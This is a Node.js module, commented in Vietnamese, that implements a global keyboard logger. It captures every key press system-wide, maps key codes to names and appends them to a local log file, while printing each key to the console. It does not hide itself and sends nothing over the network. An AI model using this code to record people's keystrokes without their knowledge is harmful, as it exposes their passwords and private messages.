const k = require('node-global-key-listener');
const moment = require('moment');
const fs = require('fs');
const path = require('path');

class KeyboardLogger {
    constructor(logFile = 'keystrokes.txt') {
        this.logFile = logFile;
        this.listener = new k.GlobalKeyboardListener();
        this.isLogging = false;
        this.logBuffer = [];
        this.bufferSize = 10; // Ghi file sau mỗi 10 phím
        this.lastActivity = null;
        
        // Thêm cơ chế debounce để chống trùng lặp
        this.lastKeyTime = {};
        this.debounceDelay = 100; // milliseconds
        
        // Tạo file log nếu chưa tồn tại
        this.initializeLogFile();
        
        console.log('Keyboard Logger initialized');
        console.log('Log file:', path.resolve(this.logFile));
    }

    initializeLogFile() {
        try {
            if (!fs.existsSync(this.logFile)) {
                fs.writeFileSync(this.logFile, `=== KEYBOARD LOG STARTED ===\nTimestamp: ${moment().format('YYYY-MM-DD HH:mm:ss')}\n\n`);
                console.log('Log file created:', this.logFile);
            }
        } catch (error) {
            console.error('Error creating log file:', error);
        }
    }

    start() {
        if (this.isLogging) {
            console.log('Keyboard logging is already running');
            return;
        }

        this.isLogging = true;
        console.log('Starting keyboard logging...');
        console.log('Press CTRL+C to stop logging');

        // Lắng nghe sự kiện nhấn phím
        try {
            this.listener.addListener((key, down) => {
                if (!this.isLogging) return;

                try {
                    // Chỉ xử lý sự kiện nhấn phím (state = 'DOWN'), không xử lý sự kiện nhả phím (state = 'UP')
                    if (key.state !== 'DOWN') return;

                    const timestamp = moment().format('YYYY-MM-DD HH:mm:ss.SSS');
                    const keyName = this.getKeyName(key);
                    
                    // Cơ chế debounce - ngăn chặn các sự kiện trùng lặp trong khoảng thời gian ngắn
                    const now = Date.now();
                    if (this.lastKeyTime[keyName] && (now - this.lastKeyTime[keyName] < this.debounceDelay)) {
                        return; // Bỏ qua sự kiện trùng lặp
                    }
                    this.lastKeyTime[keyName] = now;
                    
                    const logEntry = `${keyName}\n`;
                    
                    // Thêm vào buffer
                    this.logBuffer.push(logEntry);
                    this.lastActivity = new Date();
                    
                    // Ghi buffer ra file khi đủ kích thước
                    if (this.logBuffer.length >= this.bufferSize) {
                        this.flushBuffer();
                    }

                    // Hiển thị thông báo trong console
                    console.log(keyName);
                } catch (error) {
                    console.error('Error processing keystroke:', error);
                    // Không dừng chương trình khi có lỗi xử lý phím
                }
            });
        } catch (error) {
            console.error('Error setting up keyboard listener:', error);
            throw error;
        }

        // Xử lý tín hiệu dừng
        process.on('SIGINT', () => {
            this.stop();
        });

        console.log('Keyboard logging started successfully!');
    }

    stop() {
        if (!this.isLogging) {
            console.log('Keyboard logging is not running');
            return;
        }

        this.isLogging = false;
        
        // Ghi hết buffer còn lại ra file
        this.flushBuffer();
        
        // Thêm dòng kết thúc
        const endLog = `\n=== KEYBOARD LOG STOPPED ===\nTimestamp: ${moment().format('YYYY-MM-DD HH:mm:ss')}\n`;
        
        try {
            fs.appendFileSync(this.logFile, endLog);
            console.log('\n\nKeyboard logging stopped successfully!');
            console.log('Log saved to:', path.resolve(this.logFile));
        } catch (error) {
            console.error('Error writing end log:', error);
        }
        
        // Dừng listener
        try {
            this.listener.kill();
        } catch (error) {
            console.error('Error stopping listener:', error);
        }
        
        process.exit(0);
    }

    flushBuffer() {
        if (this.logBuffer.length === 0) return;
        
        try {
            const content = this.logBuffer.join('');
            fs.appendFileSync(this.logFile, content);
            this.logBuffer = [];
        } catch (error) {
            console.error('Error writing to log file:', error);
        }
    }

    getKeyName(key) {
        // Xử lý object từ node-global-key-listener
        if (key && typeof key === 'object' && key.name) {
            // Lấy tên phím từ thuộc tính name
            let keyName = key.name;
            
            // Chuyển đổi các tên phím đặc biệt
            const keyMap = {
                'SPACE': 'SPACE',
                'RETURN': 'ENTER',
                'ESCAPE': 'ESC',
                'TAB': 'TAB',
                'BACK': 'BACKSPACE',
                'DELETE': 'DELETE',
                'HOME': 'HOME',
                'END': 'END',
                'PRIOR': 'PAGE_UP',
                'NEXT': 'PAGE_DOWN',
                'INSERT': 'INSERT',
                'CAPITAL': 'CAPS_LOCK',
                'NUMLOCK': 'NUM_LOCK',
                'SCROLL': 'SCROLL_LOCK',
                'SNAPSHOT': 'PRINT_SCREEN',
                'PAUSE': 'PAUSE',
                'LEFT': 'LEFT_ARROW',
                'RIGHT': 'RIGHT_ARROW',
                'UP': 'UP_ARROW',
                'DOWN': 'DOWN_ARROW',
                'LSHIFT': 'LEFT_SHIFT',
                'RSHIFT': 'RIGHT_SHIFT',
                'LCONTROL': 'LEFT_CTRL',
                'RCONTROL': 'RIGHT_CTRL',
                'LMENU': 'LEFT_ALT',
                'RMENU': 'RIGHT_ALT',
                'LWIN': 'LEFT_WIN',
                'RWIN': 'RIGHT_WIN',
                'APPS': 'MENU',
                'F1': 'F1', 'F2': 'F2', 'F3': 'F3', 'F4': 'F4',
                'F5': 'F5', 'F6': 'F6', 'F7': 'F7', 'F8': 'F8',
                'F9': 'F9', 'F10': 'F10', 'F11': 'F11', 'F12': 'F12'
            };
            
            // Kiểm tra trong map
            if (keyMap[keyName]) {
                return keyMap[keyName];
            }
            
            // Nếu là ký tự đơn, trả về chính nó
            if (keyName.length === 1) {
                return keyName;
            }
            
            // Mặc định trả về tên phím
            return keyName;
        }
        
        // Xử lý các kiểu dữ liệu khác (cho tương thích ngược)
        let keyString = '';
        
        if (typeof key === 'string') {
            keyString = key;
        } else if (typeof key === 'number') {
            keyString = key.toString();
        } else if (key && typeof key === 'object') {
            // Xử lý object - kiểm tra các thuộc tính phổ biến
            if (key.name) {
                keyString = key.name;
            } else if (key.key) {
                keyString = key.key;
            } else if (key.code) {
                keyString = key.code;
            } else if (key.vk) {
                // Virtual key code
                keyString = this.getVirtualKeyName(key.vk);
            } else {
                // Debug: log object structure để hiểu rõ hơn
                console.log('Key object structure:', JSON.stringify(key));
                keyString = 'UNKNOWN_KEY';
            }
        } else if (key && key.toString && key.toString !== Object.prototype.toString) {
            keyString = key.toString();
        } else {
            return 'UNKNOWN';
        }

        // Nếu kết quả vẫn là object hoặc không hợp lệ
        if (typeof keyString !== 'string' || keyString === '[object Object]') {
            return 'UNKNOWN';
        }

        // Chuyển đổi mã phím thành tên phím dễ đọc
        const keyMap = {
            'space': 'SPACE',
            'return': 'ENTER',
            'escape': 'ESC',
            'tab': 'TAB',
            'backspace': 'BACKSPACE',
            'delete': 'DELETE',
            'home': 'HOME',
            'end': 'END',
            'page up': 'PAGE_UP',
            'page down': 'PAGE_DOWN',
            'insert': 'INSERT',
            'caps lock': 'CAPS_LOCK',
            'num lock': 'NUM_LOCK',
            'scroll lock': 'SCROLL_LOCK',
            'print screen': 'PRINT_SCREEN',
            'pause': 'PAUSE',
            'left arrow': 'LEFT_ARROW',
            'right arrow': 'RIGHT_ARROW',
            'up arrow': 'UP_ARROW',
            'down arrow': 'DOWN_ARROW',
            'left shift': 'LEFT_SHIFT',
            'right shift': 'RIGHT_SHIFT',
            'left ctrl': 'LEFT_CTRL',
            'right ctrl': 'RIGHT_CTRL',
            'left alt': 'LEFT_ALT',
            'right alt': 'RIGHT_ALT',
            'left windows': 'LEFT_WIN',
            'right windows': 'RIGHT_WIN',
            'menu': 'MENU',
            'f1': 'F1', 'f2': 'F2', 'f3': 'F3', 'f4': 'F4',
            'f5': 'F5', 'f6': 'F6', 'f7': 'F7', 'f8': 'F8',
            'f9': 'F9', 'f10': 'F10', 'f11': 'F11', 'f12': 'F12'
        };

        // Chuyển thành chữ thường để so sánh
        const lowerKey = keyString.toLowerCase()
        
        // Kiểm tra trong map
        if (keyMap[lowerKey]) {
            return keyMap[lowerKey];
        }
        
        // Nếu là ký tự đơn, trả về chính nó
        if (keyString.length === 1) {
            return keyString;
        }
        
        // Mặc định trả về key đã chuyển thành chữ hoa
        return keyString;
    }

    getVirtualKeyName(vk) {
        // Map virtual key codes sang tên phím
        const vkMap = {
            8: 'BACKSPACE',
            9: 'TAB',
            13: 'ENTER',
            16: 'SHIFT',
            17: 'CTRL',
            18: 'ALT',
            19: 'PAUSE',
            20: 'CAPS_LOCK',
            27: 'ESC',
            32: 'SPACE',
            33: 'PAGE_UP',
            34: 'PAGE_DOWN',
            35: 'END',
            36: 'HOME',
            37: 'LEFT_ARROW',
            38: 'UP_ARROW',
            39: 'RIGHT_ARROW',
            40: 'DOWN_ARROW',
            45: 'INSERT',
            46: 'DELETE',
            48: '0', 49: '1', 50: '2', 51: '3', 52: '4', 53: '5', 54: '6', 55: '7', 56: '8', 57: '9',
            65: 'A', 66: 'B', 67: 'C', 68: 'D', 69: 'E', 70: 'F', 71: 'G', 72: 'H', 73: 'I', 74: 'J', 75: 'K', 76: 'L', 77: 'M',
            78: 'N', 79: 'O', 80: 'P', 81: 'Q', 82: 'R', 83: 'S', 84: 'T', 85: 'U', 86: 'V', 87: 'W', 88: 'X', 89: 'Y', 90: 'Z',
            91: 'LEFT_WIN', 92: 'RIGHT_WIN',
            93: 'MENU',
            112: 'F1', 113: 'F2', 114: 'F3', 115: 'F4', 116: 'F5', 117: 'F6', 118: 'F7', 119: 'F8', 120: 'F9', 121: 'F10', 122: 'F11', 123: 'F12',
            144: 'NUM_LOCK', 145: 'SCROLL_LOCK'
        };
        
        return vkMap[vk] || `VK_${vk}`;
    }

    getStatus() {
        return {
            isLogging: this.isLogging,
            logFile: this.logFile,
            bufferSize: this.logBuffer.length,
            lastActivity: this.lastActivity
        };
    }
}

module.exports = KeyboardLogger;